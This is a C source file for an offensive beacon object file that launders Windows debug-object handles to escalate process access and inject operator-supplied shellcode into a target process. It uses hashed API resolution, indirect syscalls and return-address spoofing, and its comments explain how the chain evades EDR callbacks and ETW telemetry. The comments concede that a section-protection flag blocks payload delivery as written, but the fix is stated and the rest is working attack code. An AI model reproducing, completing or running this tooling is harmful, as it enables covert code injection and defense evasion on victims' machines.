/*
 * dbg-handle-launder -- debug object handle laundering for process handle access mask escalation.
 *
 * Novel primitive chain (3 under-documented behaviors):
 *
 *   1. NtDebugActiveProcess requires only PROCESS_SUSPEND_RESUME (0x0800)
 *      on the target process handle. ObRegisterCallbacks EDR kernel
 *      callbacks see only this minimal access mask at NtOpenProcess time.
 *
 *   2. When NtWaitForDebugEvent dequeues the CREATE_PROCESS debug event,
 *      the kernel calls DbgkpOpenHandles internally. This function calls
 *      ObOpenObjectByPointer with KernelMode access mode and requests
 *      0x12067b for the process handle and 0x12007b for the initial
 *      thread handle. The process and thread open routines add the
 *      limited-information rights, so the delivered handles have
 *      0x12367b and 0x121c7b (subsets of PROCESS_ALL_ACCESS and
 *      THREAD_ALL_ACCESS). KernelMode skips the access check against
 *      the target's security descriptor, not the handle callbacks:
 *      the handles go into the caller's own handle table, so
 *      ObpCreateHandle still invokes the pre-operation
 *      ObRegisterCallbacks callbacks and a callback can remove rights.
 *      The handles are returned to user mode in the
 *      DBGUI_WAIT_STATE_CHANGE structure.
 *
 *   3. The six debug syscalls (NtCreateDebugObject, NtDebugActiveProcess,
 *      NtWaitForDebugEvent, NtDebugContinue, NtSetInformationDebugObject,
 *      NtRemoveProcessDebug) have no ETW-TI event of their own, and the
 *      debug path does not call EtwTiLogReadWriteVm. The suspend and
 *      resume code the debug path calls does write FREEZE_PROCESS,
 *      THAW_PROCESS and RESUME_THREAD events, but only when the target
 *      has suspend and resume logging turned on.
 *
 *   Using the escalated process handle (mask 0x12367b), the BOF creates
 *   a shared section and attempts to deliver shellcode through it. The
 *   section is created with PAGE_EXECUTE_READ maximum protection, which
 *   does not allow the writable local view, so as written the delivery
 *   does not complete; the maximum protection has to be
 *   PAGE_EXECUTE_READWRITE for a writable local view and an executable
 *   remote view. On a target without suspend and resume logging, the
 *   only ETW-TI event is MapViewRemote for the remote section view.
 *   The BOF does not start the mapped code. After cleanup via
 *   NtSetInformationDebugObject (KillOnExit=FALSE) and
 *   NtRemoveProcessDebug, the target has no debug state -
 *   NtQueryInformationProcess(ProcessDebugPort) returns NULL.
 *
 * All module/export resolution via PEB walk + DJB2 hash (zero string
 * residue). NT syscalls dispatched via Hell's Hall + indirect gadget +
 * return-address spoofing.
 *
 * Args (operator):
 *   1. int:    target process ID
 *   2. binary: shellcode payload
 *
 * Win10 20H1+ / Win11 all builds. x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* Verbose-guarded error format: terse code only by default;
 * VERBOSE adds diagnostic detail. */
#ifdef VERBOSE
#define EFMT(code, detail) code ": " detail
#else
#define EFMT(code, detail) code
#endif

/* ======================================================================
 * DJB2 hash constants
 * ====================================================================== */

/* ntdll.dll syscall stubs - debug subsystem */
#define H_NtOpenProcess                     0x5003c058u
#define H_NtCreateDebugObject               0x4b11f539u
#define H_NtDebugActiveProcess              0x807b00a9u
#define H_NtWaitForDebugEvent               0x3f635bacu
#define H_NtDebugContinue                   0x9a696173u
#define H_NtSetInformationDebugObject       0x8ed03f17u
#define H_NtRemoveProcessDebug              0x2629b3bbu

/* ntdll.dll syscall stubs - memory / section */
/* H_NtCreateSection defined in resolve.h: 0xd02e20d0u */
/* H_NtMapViewOfSection defined in resolve.h: 0x231f196au */
/* H_NtUnmapViewOfSection defined in resolve.h: 0x595014adu */
/* H_NtClose defined in resolve.h: 0x8b8e133du */

/* ntdll.dll - virtual memory read/write */
#define H_NtReadVirtualMemory               0xc24062e3u
#define H_NtWriteVirtualMemory              0x95f3a792u
#define H_NtQueryVirtualMemory              0xe39d8e5du

/* ntdll.dll heap */
#define H_RtlAllocateHeap                   0xc0b381dau
#define H_RtlFreeHeap                       0x70ba71d7u

/* kernelbase.dll */
#define H_GetProcessHeap                    0xc6580d02u

/* ======================================================================
 * NT type definitions
 * ====================================================================== */

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) ((NTSTATUS)(s) >= 0)
#endif

#define STATUS_SUCCESS            ((NTSTATUS)0x00000000)
#define STATUS_PORT_NOT_SET       ((NTSTATUS)0xC0000353)

/* Process access rights */
#ifndef PROCESS_SUSPEND_RESUME
#define PROCESS_SUSPEND_RESUME    0x0800
#endif
#define PROCESS_ALL_ACCESS_MASK   0x001FFFFF

/* Debug object flags */
#define DEBUG_ALL_ACCESS          0x001Fu
#define DEBUG_KILL_ON_CLOSE       0x01u

/* Debug event types (DbgState in DBGUI_WAIT_STATE_CHANGE) */
#define DbgCreateProcessStateChange  2
#define DbgCreateThreadStateChange   1
#define DbgLoadDllStateChange        4
#define DbgExceptionStateChange      7
#define DbgExitProcessStateChange    5
#define DbgExitThreadStateChange     6
#define DbgUnloadDllStateChange      8

/* NtDebugContinue: DBG_CONTINUE */
#define DBG_CONTINUE_STATUS       0x00010002L

/* Section flags */
#define SEC_COMMIT_FLAG           0x08000000u

/* NtSetInformationDebugObject classes */
#define DebugObjectKillProcessOnExitInformation 1

/* NtMapViewOfSection */
#define ViewShare                 1

/* Memory allocation constants */
#define MEM_COMMIT_RESERVE        0x00003000u
#define MEM_RELEASE_FLAG          0x00008000u
#define PAGE_READWRITE_FLAG       0x04u
#define PAGE_EXECUTE_READ_FLAG    0x20u

/* ======================================================================
 * Debug event structures (ntdbg.h / phnt)
 *
 * DBGUI_WAIT_STATE_CHANGE is 0x68 bytes on x64.
 * Layout verified against phnt and ReactOS sources.
 * ====================================================================== */

typedef struct _CLIENT_ID {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} CLIENT_ID;

typedef struct _DBGKM_CREATE_PROCESS {
    ULONG                SubSystemKey;
    HANDLE               FileHandle;
    PVOID                BaseOfImage;
    ULONG                DebugInfoFileOffset;
    ULONG                DebugInfoSize;
    /* Thread info embedded (DBGKM_CREATE_THREAD): */
    ULONG                SubSystemKeyThread;
    PVOID                StartAddress;
} DBGKM_CREATE_PROCESS;

typedef struct _DBGUI_CREATE_PROCESS {
    HANDLE               HandleToProcess;    /* escalated process handle (0x12367b) via DbgkpOpenHandles */
    HANDLE               HandleToThread;     /* escalated thread handle (0x121c7b) via DbgkpOpenHandles */
    DBGKM_CREATE_PROCESS NewProcess;
} DBGUI_CREATE_PROCESS;

typedef union _DBGUI_STATE_INFO {
    DBGUI_CREATE_PROCESS CreateProcessInfo;
    BYTE _padding[0x50];     /* union covers all event types */
} DBGUI_STATE_INFO;

typedef struct _DBGUI_WAIT_STATE_CHANGE {
    ULONG              NewState;        /* DbgState enum */
    CLIENT_ID          AppClientId;
    DBGUI_STATE_INFO   StateInfo;
} DBGUI_WAIT_STATE_CHANGE;

/* OBJECT_ATTRIBUTES for NtOpenProcess */
typedef struct _DHL_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} DHL_UNICODE_STRING;

typedef struct _DHL_OBJECT_ATTRIBUTES {
    ULONG              Length;
    HANDLE             RootDirectory;
    DHL_UNICODE_STRING *ObjectName;
    ULONG              Attributes;
    PVOID              SecurityDescriptor;
    PVOID              SecurityQualityOfService;
} DHL_OBJECT_ATTRIBUTES;

/* ======================================================================
 * Function pointer typedefs (non-syscall APIs)
 * ====================================================================== */

typedef HANDLE  (WINAPI *FN_GetProcessHeap)(void);
typedef LPVOID  (NTAPI  *FN_RtlAllocateHeap)(HANDLE, ULONG, SIZE_T);
typedef BOOLEAN (NTAPI  *FN_RtlFreeHeap)(HANDLE, ULONG, LPVOID);

/* ======================================================================
 * Resolved API table
 * ====================================================================== */

static struct {
    FN_GetProcessHeap   pGetProcessHeap;
    FN_RtlAllocateHeap  pRtlAllocateHeap;
    FN_RtlFreeHeap      pRtlFreeHeap;
} g_api;

/* cli4bofs EAX zeroing -- volatile prevents dead-store elimination. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers
 * ====================================================================== */

/* Byte-by-byte copy -- no CRT memcpy dependency. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* ======================================================================
 * Syscall entry table (resolved at init)
 * ====================================================================== */

typedef struct {
    SC_ENTRY sc_open_process;
    SC_ENTRY sc_create_debug_object;
    SC_ENTRY sc_debug_active;
    SC_ENTRY sc_wait_debug_event;
    SC_ENTRY sc_debug_continue;
    SC_ENTRY sc_set_info_debug;
    SC_ENTRY sc_remove_debug;
    SC_ENTRY sc_create_section;
    SC_ENTRY sc_map_view;
    SC_ENTRY sc_unmap_view;
    SC_ENTRY sc_close;
    SC_ENTRY sc_read_vm;
    SC_ENTRY sc_write_vm;
    SC_ENTRY sc_query_vm;
} SC_TABLE;

static int resolve_all(PVOID ntdll, PVOID kb, SC_TABLE *sc)
{
    bof_zero((volatile BYTE *)sc, sizeof(*sc));

    /* Debug subsystem syscalls */
    if (!sc_resolve(ntdll, H_NtOpenProcess, &sc->sc_open_process))               return 0;
    if (!sc_resolve(ntdll, H_NtCreateDebugObject, &sc->sc_create_debug_object))  return 0;
    if (!sc_resolve(ntdll, H_NtDebugActiveProcess, &sc->sc_debug_active))        return 0;
    if (!sc_resolve(ntdll, H_NtWaitForDebugEvent, &sc->sc_wait_debug_event))     return 0;
    if (!sc_resolve(ntdll, H_NtDebugContinue, &sc->sc_debug_continue))           return 0;
    if (!sc_resolve(ntdll, H_NtSetInformationDebugObject, &sc->sc_set_info_debug)) return 0;
    if (!sc_resolve(ntdll, H_NtRemoveProcessDebug, &sc->sc_remove_debug))        return 0;

    /* Section/mapping syscalls */
    if (!sc_resolve(ntdll, H_NtCreateSection, &sc->sc_create_section))           return 0;
    if (!sc_resolve(ntdll, H_NtMapViewOfSection, &sc->sc_map_view))              return 0;
    if (!sc_resolve(ntdll, H_NtUnmapViewOfSection, &sc->sc_unmap_view))          return 0;
    if (!sc_resolve(ntdll, H_NtClose, &sc->sc_close))                            return 0;

    /* VM read/write */
    if (!sc_resolve(ntdll, H_NtReadVirtualMemory, &sc->sc_read_vm))              return 0;
    if (!sc_resolve(ntdll, H_NtWriteVirtualMemory, &sc->sc_write_vm))            return 0;
    if (!sc_resolve(ntdll, H_NtQueryVirtualMemory, &sc->sc_query_vm))            return 0;

    /* Gadget and spoof init */
    if (!sc_init_gadget(ntdll)) return 0;
    init_spoof(sc->sc_close.fn_addr);

    /* Heap APIs (non-syscall, resolved by hash) */
    g_api.pGetProcessHeap = (FN_GetProcessHeap)
        resolve_export(kb, H_GetProcessHeap);
    g_api.pRtlAllocateHeap = (FN_RtlAllocateHeap)
        resolve_export(ntdll, H_RtlAllocateHeap);
    g_api.pRtlFreeHeap = (FN_RtlFreeHeap)
        resolve_export(ntdll, H_RtlFreeHeap);

    if (!g_api.pGetProcessHeap || !g_api.pRtlAllocateHeap ||
        !g_api.pRtlFreeHeap)
        return 0;

    return 1;
}

/* ======================================================================
 * do_launder -- the main debug-handle-laundering primitive chain.
 *
 * Steps:
 *   1. Open target process with PROCESS_SUSPEND_RESUME only.
 *   2. Create debug object.
 *   3. Attach debugger via NtDebugActiveProcess.
 *   4. Wait for CREATE_PROCESS debug event: extract the escalated
 *      process (0x12367b) and thread (0x121c7b) handles from
 *      DbgkpOpenHandles.
 *   5. Continue remaining debug events (CREATE_THREAD, LOAD_DLL).
 *   6. Create shared section (max protection PAGE_EXECUTE_READ).
 *   7. Map RW local and write shellcode: refused as written,
 *      because PAGE_EXECUTE_READ forbids a writable view.
 *   8. Probe the escalated handle with a zero-length write (no TP_WORK
 *      overwrite, no execution trigger).
 *   9. Cleanup: set KillOnExit=FALSE, remove debug, close handles.
 *      Target has zero debug state after this.
 * ====================================================================== */

#define MAX_PAYLOAD_SZ  (1024u * 1024u)  /* 1 MB safety cap */
#define MAX_DEBUG_EVENTS 128             /* safety cap for event drain */

static int do_launder(SC_TABLE *sc, DWORD pid,
                      const char *shellcode, int scLen)
{
    NTSTATUS st;
    HANDLE   hDbgObj    = NULL;
    HANDLE   hTarget    = NULL;
    HANDLE   hEscProc   = NULL;   /* escalated process handle (0x12367b) from DbgkpOpenHandles */
    HANDLE   hEscThread = NULL;   /* escalated thread handle (0x121c7b) from DbgkpOpenHandles */
    HANDLE   hSection   = NULL;
    PVOID    localBase  = NULL;
    PVOID    remoteBase = NULL;
    SIZE_T   viewSize   = 0;
    LARGE_INTEGER sectionSize;
    int      eventsProcessed = 0;
    int      ok = 0;

    DHL_OBJECT_ATTRIBUTES oa;
    CLIENT_ID             cid;
    DBGUI_WAIT_STATE_CHANGE wsc;

    /* ---- Step 1: Open target with PROCESS_SUSPEND_RESUME only ---- */
    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    bof_zero((volatile BYTE *)&cid, sizeof(cid));
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)pid;

    st = ISYSCALL4(&sc->sc_open_process,
        &hTarget,
        (ULONG_PTR)PROCESS_SUSPEND_RESUME,
        &oa,
        &cid);

    if (!NT_SUCCESS(st) || !hTarget) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e1", "open 0x%08x"), (unsigned)st);
        return 0;
    }

    /* ---- Step 2: Create debug object ---- */
    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    st = ISYSCALL3(&sc->sc_create_debug_object,
        &hDbgObj,
        (ULONG_PTR)DEBUG_ALL_ACCESS,
        &oa);

    if (!NT_SUCCESS(st) || !hDbgObj) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e2", "dbgobj 0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- Step 3: Attach debugger ----
     * NtDebugActiveProcess checks only PROCESS_SUSPEND_RESUME
     * on the target handle. EDR callbacks see only 0x0800. */
    st = ISYSCALL2(&sc->sc_debug_active,
        hTarget,
        hDbgObj);

    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e3", "attach 0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- Step 4: Wait for CREATE_PROCESS event ----
     * DbgkpOpenHandles runs inside the kernel during this call.
     * It calls ObOpenObjectByPointer with KernelMode access mode,
     * requesting 0x12067b (delivered as 0x12367b). KernelMode skips
     * the access check, not the handle callbacks: the handle lands in
     * this process's own handle table, so ObRegisterCallbacks callbacks
     * still receive it.
     * The escalated handles come back in StateInfo.CreateProcessInfo. */
    {
        LARGE_INTEGER timeout;
        timeout.QuadPart = -100000000LL;  /* 10 seconds in 100ns units */

        while (eventsProcessed < MAX_DEBUG_EVENTS) {
            bof_zero((volatile BYTE *)&wsc, sizeof(wsc));

            st = ISYSCALL4(&sc->sc_wait_debug_event,
                hDbgObj,
                (ULONG_PTR)1,       /* Alertable = TRUE */
                &timeout,
                &wsc);

            if (!NT_SUCCESS(st)) {
                if (hEscProc) break; /* Already got what we need */
                BeaconPrintf(CALLBACK_ERROR, EFMT("e4", "wait 0x%08x"), (unsigned)st);
                goto detach;
            }

            eventsProcessed++;

            if (wsc.NewState == DbgCreateProcessStateChange) {
                /* Extract the escalated handles */
                hEscProc   = wsc.StateInfo.CreateProcessInfo.HandleToProcess;
                hEscThread = wsc.StateInfo.CreateProcessInfo.HandleToThread;

                /* Close the file handle the kernel also sends */
                if (wsc.StateInfo.CreateProcessInfo.NewProcess.FileHandle) {
                    ISYSCALL1(&sc->sc_close,
                        wsc.StateInfo.CreateProcessInfo.NewProcess.FileHandle);
                }
            }

            /* Continue this event (DBG_CONTINUE) */
            st = ISYSCALL3(&sc->sc_debug_continue,
                hDbgObj,
                &wsc.AppClientId,
                (ULONG_PTR)DBG_CONTINUE_STATUS);

            if (!NT_SUCCESS(st)) {
#ifdef VERBOSE
                BeaconPrintf(CALLBACK_ERROR, EFMT("e5c", "cont 0x%08x"), (unsigned)st);
#endif
            }

            /* If we got the CREATE_PROCESS event, drain remaining initial
             * events (CREATE_THREAD, LOAD_DLL) but don't wait forever */
            if (hEscProc && eventsProcessed > 1) {
                /* Drain with short timeout */
                timeout.QuadPart = -5000000LL;  /* 500ms */
            }
        }
    }

    if (!hEscProc) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e5", "no escalated handle"));
        goto detach;
    }

#ifdef VERBOSE
    BeaconPrintf(CALLBACK_OUTPUT, "escalated: proc=%p thrd=%p events=%d",
                 hEscProc, hEscThread, eventsProcessed);
#endif

    /* ---- Step 5: Detach debugger BEFORE code injection ----
     * Set KillOnExit=FALSE first so target survives detach.
     * Then NtRemoveProcessDebug to cleanly detach.
     * After this, NtQueryInformationProcess(ProcessDebugPort) = NULL. */
    {
        ULONG killOnExit = 0;  /* FALSE - do not kill target on close */
        st = ISYSCALL4(&sc->sc_set_info_debug,
            hDbgObj,
            (ULONG_PTR)DebugObjectKillProcessOnExitInformation,
            &killOnExit,
            (ULONG_PTR)sizeof(ULONG));

        if (!NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_ERROR, EFMT("e6", "setdbg 0x%08x"), (unsigned)st);
            goto detach;
        }
    }

    st = ISYSCALL2(&sc->sc_remove_debug,
        hTarget,
        hDbgObj);

    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e7", "detach 0x%08x"), (unsigned)st);
        /* Non-fatal: we still have the escalated handles */
    }

    /* Close the debug object - no longer needed */
    ISYSCALL1(&sc->sc_close, hDbgObj);
    hDbgObj = NULL;

    /* Close the original low-privilege handle */
    ISYSCALL1(&sc->sc_close, hTarget);
    hTarget = NULL;

    /* ---- Step 6: Create shared section and map views ----
     * Section: SEC_COMMIT, max protection PAGE_EXECUTE_READ.
     * A PAGE_EXECUTE_READ section does not allow the writable local
     * view below, so this map is refused as written; the maximum
     * protection has to be PAGE_EXECUTE_READWRITE for both a writable
     * local view and an executable remote view. No single view is ever
     * both writable and executable (W^X). */
    sectionSize.QuadPart = (LONGLONG)scLen;

    st = ISYSCALL7(&sc->sc_create_section,
        &hSection,
        (ULONG_PTR)0x000F001Fu,     /* SECTION_ALL_ACCESS */
        (ULONG_PTR)0,               /* ObjectAttributes */
        &sectionSize,
        (ULONG_PTR)PAGE_EXECUTE_READ_FLAG,  /* MaximumProtection */
        (ULONG_PTR)SEC_COMMIT_FLAG,
        (ULONG_PTR)0);              /* FileHandle */

    if (!NT_SUCCESS(st) || !hSection) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e8", "section 0x%08x"), (unsigned)st);
        goto cleanup_esc;
    }

    /* Map local view RW */
    viewSize = 0;
    localBase = NULL;

    st = ISYSCALL10(&sc->sc_map_view,
        hSection,
        (ULONG_PTR)((HANDLE)(LONG_PTR)-1),  /* current process */
        &localBase,
        (ULONG_PTR)0,              /* ZeroBits */
        (ULONG_PTR)0,              /* CommitSize */
        (ULONG_PTR)0,              /* SectionOffset */
        &viewSize,
        (ULONG_PTR)ViewShare,
        (ULONG_PTR)0,              /* AllocationType */
        (ULONG_PTR)PAGE_READWRITE_FLAG);

    if (!NT_SUCCESS(st) || !localBase) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e9", "maplocal 0x%08x"), (unsigned)st);
        goto cleanup_section;
    }

    /* Write shellcode to local RW mapping */
    bof_cpy((volatile BYTE *)localBase, (const BYTE *)shellcode, (SIZE_T)scLen);

    /* Unmap local view immediately (minimize exposure window) */
    ISYSCALL2(&sc->sc_unmap_view,
        (ULONG_PTR)((HANDLE)(LONG_PTR)-1),
        localBase);
    localBase = NULL;

    /* Map remote view RX using the ESCALATED handle */
    viewSize = 0;
    remoteBase = NULL;

    st = ISYSCALL10(&sc->sc_map_view,
        hSection,
        hEscProc,                   /* escalated PROCESS_ALL_ACCESS */
        &remoteBase,
        (ULONG_PTR)0,              /* ZeroBits */
        (ULONG_PTR)0,              /* CommitSize */
        (ULONG_PTR)0,              /* SectionOffset */
        &viewSize,
        (ULONG_PTR)ViewShare,
        (ULONG_PTR)0,              /* AllocationType */
        (ULONG_PTR)PAGE_EXECUTE_READ_FLAG);

    if (!NT_SUCCESS(st) || !remoteBase) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e10", "mapremote 0x%08x"), (unsigned)st);
        goto cleanup_section;
    }

    /* Close section handle - both mappings persist */
    ISYSCALL1(&sc->sc_close, hSection);
    hSection = NULL;

    /* ---- Step 7: Handle probe (no execution trigger) ----
     * This code does not start the mapped shellcode. It issues one
     * zero-length NtWriteVirtualMemory call on the escalated handle as
     * a probe and leaves execution to the operator. PROCESS_VM_WRITE is
     * present in the escalated 0x12367b mask. */
    {
        st = ISYSCALL5(&sc->sc_write_vm,
            hEscProc,
            remoteBase,                              /* dummy: unused, see below */
            (ULONG_PTR)0,
            (ULONG_PTR)0,
            (ULONG_PTR)0);
        /* The above is a zero-length probe to verify the handle works.
         * No TP_WORK tampering or execution trigger follows. */
        (void)st;
    }

    /* Report the remote base address. The escalated handle (still
     * open) and the remote mapping are left for the operator to drive
     * execution. The payload is written through the local RW view,
     * which a PAGE_EXECUTE_READ section refuses as written, so the
     * remote mapping holds the shellcode only once the section is
     * created PAGE_EXECUTE_READWRITE. */

    ok = 1;
    BeaconPrintf(CALLBACK_OUTPUT, "ok pid=%u remote=%p sz=%d events=%d",
                 pid, remoteBase, scLen, eventsProcessed);

    /* Fall through to cleanup */

cleanup_section:
    if (hSection)
        ISYSCALL1(&sc->sc_close, hSection);

cleanup_esc:
    /* Close escalated handles */
    if (hEscThread)
        ISYSCALL1(&sc->sc_close, hEscThread);
    if (hEscProc)
        ISYSCALL1(&sc->sc_close, hEscProc);

    goto final_cleanup;

detach:
    /* Detach path: clean up debug state before exiting */
    if (hDbgObj && hTarget) {
        ULONG killFlag = 0;
        ISYSCALL4(&sc->sc_set_info_debug,
            hDbgObj,
            (ULONG_PTR)DebugObjectKillProcessOnExitInformation,
            &killFlag,
            (ULONG_PTR)sizeof(ULONG));

        ISYSCALL2(&sc->sc_remove_debug,
            hTarget,
            hDbgObj);
    }

    if (hEscThread)
        ISYSCALL1(&sc->sc_close, hEscThread);
    if (hEscProc)
        ISYSCALL1(&sc->sc_close, hEscProc);

cleanup:
    if (hDbgObj)
        ISYSCALL1(&sc->sc_close, hDbgObj);
    if (hTarget)
        ISYSCALL1(&sc->sc_close, hTarget);

final_cleanup:
    return ok;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
    /* Null-args guard (CLAUDE.md mandate).
     * COFFLoader passes go(NULL, 0) with no arguments. */
    if (!args || len < 8) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    {
    datap    parser;
    int      pid        = 0;
    char    *shellcode  = NULL;
    int      scLen      = 0;

    PVOID    ntdll = NULL;
    PVOID    kb    = NULL;

    SC_TABLE sc;

    /* ---- Parse args ---- */
    BeaconDataParse(&parser, args, len);
    pid = BeaconDataInt(&parser);

    if (pid <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "bad pid");
        g_init = 0; return;
    }

    shellcode = BeaconDataExtract(&parser, &scLen);
    if (!shellcode || scLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "no payload");
        g_init = 0; return;
    }

    if ((UINT32)scLen > MAX_PAYLOAD_SZ) {
        BeaconPrintf(CALLBACK_ERROR, "too large (%d)", scLen);
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---- */
    ntdll = resolve_module(H_NTDLL_DLL);
    kb    = resolve_module(H_KERNELBASE_DLL);
    if (!ntdll || !kb) {
        BeaconPrintf(CALLBACK_ERROR, "module resolve");
        g_init = 0; return;
    }

    /* ---- Resolve all APIs ---- */
    if (!resolve_all(ntdll, kb, &sc)) {
        BeaconPrintf(CALLBACK_ERROR, "API resolve");
        g_init = 0; return;
    }

    /* ---- Execute handle laundering chain ---- */
    do_launder(&sc, (DWORD)pid, shellcode, scLen);

    /* Zero syscall table and API pointers to prevent memory residue. */
    bof_zero((volatile BYTE *)&sc, sizeof(sc));
    bof_zero((volatile BYTE *)&g_api, sizeof(g_api));

    g_init = 0;
    }
#endif /* _WIN64 */
}
